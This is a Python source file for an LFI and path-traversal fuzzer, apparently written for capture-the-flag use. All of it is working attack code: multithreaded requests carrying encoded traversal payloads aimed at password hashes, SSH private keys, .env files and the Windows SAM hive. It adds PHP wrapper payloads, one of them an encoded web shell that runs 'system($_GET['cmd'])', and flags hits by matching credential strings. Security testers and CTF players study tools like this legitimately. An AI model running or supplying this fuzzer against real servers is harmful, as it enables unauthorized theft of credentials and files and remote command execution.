#!/usr/bin/env python3
"""
lfi_tester.py - LFI / Path Traversal fuzzer for CTFs
Author: Sebastian294
"""

import argparse
import importlib.util
import os
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime

import requests

BANNER = r"""
===================================
    LFI Tester — by Sebastian294
===================================
"""

# Common LFI target files
LFI_TARGETS = {
    "linux": [
        "/etc/passwd",
        "/etc/shadow",
        "/etc/hosts",
        "/etc/hostname",
        "/etc/issue",
        "/etc/os-release",
        "/etc/crontab",
        "/etc/ssh/sshd_config",
        "/etc/apache2/apache2.conf",
        "/etc/nginx/nginx.conf",
        "/etc/mysql/my.cnf",
        "/proc/version",
        "/proc/cmdline",
        "/proc/self/environ",
        "/proc/self/cmdline",
        "/var/log/apache2/access.log",
        "/var/log/apache2/error.log",
        "/var/log/nginx/access.log",
        "/var/log/auth.log",
        "/var/log/syslog",
        "/home/$USER/.bash_history",
        "/home/$USER/.ssh/id_rsa",
        "/root/.bash_history",
        "/root/.ssh/id_rsa",
        "/var/www/html/config.php",
        "/var/www/html/.env",
    ],
    "windows": [
        "C:/Windows/System32/drivers/etc/hosts",
        "C:/Windows/System32/drivers/etc/networks",
        "C:/Windows/win.ini",
        "C:/Windows/System32/config/SAM",
        "C:/inetpub/wwwroot/web.config",
        "C:/xampp/apache/conf/httpd.conf",
        "C:/xampp/apache/logs/access.log",
        "C:/xampp/apache/logs/error.log",
        "C:/xampp/mysql/bin/my.ini",
        "C:/Users/Administrator/.ssh/id_rsa",
        "C:/boot.ini",
    ],
}

# Traversal encoding variations
TRAVERSAL_PAYLOADS = [
    "../",
    "..\\",
    "....//",
    "....\\\\",
    "%2e%2e%2f",  # URL encoded
    "%2e%2e/",
    "..%2f",
    "%2e%2e%5c",  # Backslash encoded
    "..%5c",
    "%252e%252e%252f",  # Double URL encoded
    "..%252f",
    "..%c0%af",  # UTF-8 overlong
    "..%c1%9c",
    "/",
    "%2f",
]

# PHP wrappers
PHP_WRAPPERS = [
    "php://filter/convert.base64-encode/resource={file}",
    "php://filter/read=convert.base64-encode/resource={file}",
    "php://filter/string.rot13/resource={file}",
    "php://input",
    "expect://id",
    "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=",  # <?php system($_GET['cmd']);?>
    "file://{file}",
    "zip://shell.jpg%23shell.php",
]

# Indicators that LFI succeeded
SUCCESS_INDICATORS = [
    "root:x:",  # /etc/passwd
    "[boot loader]",  # boot.ini
    "for 16-bit app",  # win.ini
    "ServerRoot",  # apache.conf
    "server_tokens",  # nginx.conf
    "BEGIN RSA",  # id_rsa
    "BEGIN OPENSSH",  # id_rsa (new format)
    "/bin/bash",  # passwd entries
    "/bin/sh",
    "www-data",
    "HTTP_USER_AGENT",  # /proc/self/environ
]


def check_requests():
    if importlib.util.find_spec("requests") is None:
        print(
            "[-] 'requests' not installed: pip install requests --break-system-packages"
        )
        sys.exit(1)


def build_payload(traversal: str, depth: int, target_file: str) -> str:
    prefix = traversal * depth
    return prefix + target_file


def is_success(response_text: str, original_text: str) -> tuple:
    if response_text == original_text:
        return False, None
    for indicator in SUCCESS_INDICATORS:
        if indicator in response_text:
            return True, indicator
    # Heuristic: significant size difference
    if len(response_text) > len(original_text) + 100:
        return True, f"response grew by {len(response_text) - len(original_text)} bytes"
    return False, None


def test_single(
    url: str,
    param: str,
    payload: str,
    method: str,
    cookies: dict,
    headers: dict,
    timeout: int,
) -> tuple:
    try:
        if method.upper() == "GET":
            params = {param: payload}
            r = requests.get(
                url,
                params=params,
                cookies=cookies,
                headers=headers,
                timeout=timeout,
                allow_redirects=True,
            )
        else:
            data = {param: payload}
            r = requests.post(
                url,
                data=data,
                cookies=cookies,
                headers=headers,
                timeout=timeout,
                allow_redirects=True,
            )
        return payload, r.status_code, r.text
    except requests.exceptions.RequestException:
        return payload, 0, ""


def get_baseline(
    url: str, param: str, method: str, cookies: dict, headers: dict, timeout: int
) -> str:
    payload, _, text = test_single(
        url, param, "BASELINE_INVALID_PATH_12345", method, cookies, headers, timeout
    )
    return text


def run_scan(
    url: str,
    param: str,
    method: str,
    os_target: str,
    depths: list,
    wrappers: bool,
    custom_file: str,
    cookies: dict,
    headers: dict,
    timeout: int,
    threads: int,
    save: bool,
    verbose: bool,
):

    print(BANNER)
    print(f"[*] Target   : {url}")
    print(f"[*] Param    : {param}")
    print(f"[*] Method   : {method.upper()}")
    print(f"[*] OS       : {os_target}")
    print(f"[*] Depths   : {depths}")
    print(f"[*] Threads  : {threads}")
    print("-" * 60)

    baseline = get_baseline(url, param, method, cookies, headers, timeout)
    print(f"[*] Baseline response size: {len(baseline)} bytes\n")

    # Build file list
    if custom_file:
        files = [custom_file]
    else:
        files = LFI_TARGETS.get(os_target, LFI_TARGETS["linux"])

    tasks = []

    # Classic traversal payloads
    for traversal in TRAVERSAL_PAYLOADS:
        for depth in depths:
            for target_file in files:
                payload = build_payload(traversal, depth, target_file)
                tasks.append(payload)

    # PHP wrappers
    if wrappers:
        for wrapper in PHP_WRAPPERS:
            for target_file in files:
                payload = wrapper.replace("{file}", target_file)
                tasks.append(payload)

    print(f"[*] Total payloads to test: {len(tasks)}\n")

    found = []
    tested = 0

    with ThreadPoolExecutor(max_workers=threads) as executor:
        futures = {
            executor.submit(
                test_single, url, param, p, method, cookies, headers, timeout
            ): p
            for p in tasks
        }
        for future in as_completed(futures):
            tested += 1
            payload, status, text = future.result()

            if verbose and tested % 50 == 0:
                print(f"  [{tested}/{len(tasks)}] testing...")

            if status == 0:
                continue

            success, indicator = is_success(text, baseline)
            if success:
                entry = {
                    "payload": payload,
                    "status": status,
                    "indicator": indicator,
                    "size": len(text),
                    "content": text[:500],
                }
                found.append(entry)
                print("\n[!!!] POTENTIAL LFI FOUND!")
                print(f"      Payload   : {payload}")
                print(f"      Status    : {status}")
                print(f"      Indicator : {indicator}")
                print(f"      Size      : {len(text)} bytes")
                print(f"      Preview   :\n{'=' * 50}")
                print(text[:300])
                print("=" * 50)

    print(f"\n[*] Scan complete — {tested} payloads tested")
    print(f"[+] Hits found: {len(found)}")

    if save and found:
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        os.makedirs("output", exist_ok=True)
        out_path = os.path.join("output", f"lfi_{ts}.txt")
        with open(out_path, "w") as f:
            for r in found:
                f.write(f"PAYLOAD: {r['payload']}\n")
                f.write(f"STATUS:  {r['status']}\n")
                f.write(f"HIT:     {r['indicator']}\n")
                f.write(f"PREVIEW:\n{r['content']}\n")
                f.write("-" * 60 + "\n")
        print(f"[+] Results saved: {out_path}")


def parse_cookies(cookie_str: str) -> dict:
    if not cookie_str:
        return {}
    cookies = {}
    for pair in cookie_str.split(";"):
        pair = pair.strip()
        if "=" in pair:
            k, v = pair.split("=", 1)
            cookies[k.strip()] = v.strip()
    return cookies


def parse_headers(header_list: list) -> dict:
    headers = {"User-Agent": "Mozilla/5.0 (CTF-Toolkit/1.0)"}
    if not header_list:
        return headers
    for h in header_list:
        if ":" in h:
            k, v = h.split(":", 1)
            headers[k.strip()] = v.strip()
    return headers


def main():
    parser = argparse.ArgumentParser(
        description="CTF Toolkit — LFI / Path Traversal Tester",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Examples:\n"
        "  python3 web/lfi_tester.py http://10.10.10.5/page.php -p file\n"
        "  python3 web/lfi_tester.py http://10.10.10.5/page.php -p file -o windows\n"
        "  python3 web/lfi_tester.py http://10.10.10.5/page.php -p file --wrappers -s\n"
        "  python3 web/lfi_tester.py http://10.10.10.5 -p file -f /etc/passwd\n"
        "  python3 web/lfi_tester.py http://10.10.10.5 -p file -c 'PHPSESSID=abc123'",
    )
    parser.add_argument("url", help="Target URL")
    parser.add_argument(
        "-p", "--param", required=True, help="Vulnerable GET/POST parameter name"
    )
    parser.add_argument(
        "-m",
        "--method",
        choices=["get", "post"],
        default="get",
        help="HTTP method (default: get)",
    )
    parser.add_argument(
        "-o",
        "--os",
        choices=["linux", "windows"],
        default="linux",
        dest="os_target",
        help="Target OS (default: linux)",
    )
    parser.add_argument(
        "-d",
        "--depths",
        nargs="+",
        type=int,
        default=[3, 4, 5, 6],
        help="Traversal depths to test (default: 3 4 5 6)",
    )
    parser.add_argument(
        "--wrappers",
        action="store_true",
        help="Also test PHP wrappers (php://, file://, data://)",
    )
    parser.add_argument(
        "-f",
        "--file",
        default=None,
        help="Test a single specific file instead of the built-in list",
    )
    parser.add_argument(
        "-c",
        "--cookies",
        default=None,
        help="Cookies string (e.g. 'PHPSESSID=abc; user=admin')",
    )
    parser.add_argument(
        "-H",
        "--header",
        nargs="*",
        dest="headers",
        help="Extra headers (e.g. -H 'X-Forwarded-For: 127.0.0.1')",
    )
    parser.add_argument(
        "-t", "--threads", type=int, default=20, help="Threads (default: 20)"
    )
    parser.add_argument(
        "--timeout", type=int, default=8, help="Request timeout in seconds (default: 8)"
    )
    parser.add_argument(
        "-s", "--save", action="store_true", help="Save hits to ./output/"
    )
    parser.add_argument(
        "-v", "--verbose", action="store_true", help="Show progress every 50 requests"
    )

    args = parser.parse_args()
    check_requests()

    cookies = parse_cookies(args.cookies)
    headers = parse_headers(args.headers)

    run_scan(
        url=args.url,
        param=args.param,
        method=args.method,
        os_target=args.os_target,
        depths=args.depths,
        wrappers=args.wrappers,
        custom_file=args.file,
        cookies=cookies,
        headers=headers,
        timeout=args.timeout,
        threads=args.threads,
        save=args.save,
        verbose=args.verbose,
    )


if __name__ == "__main__":
    main()
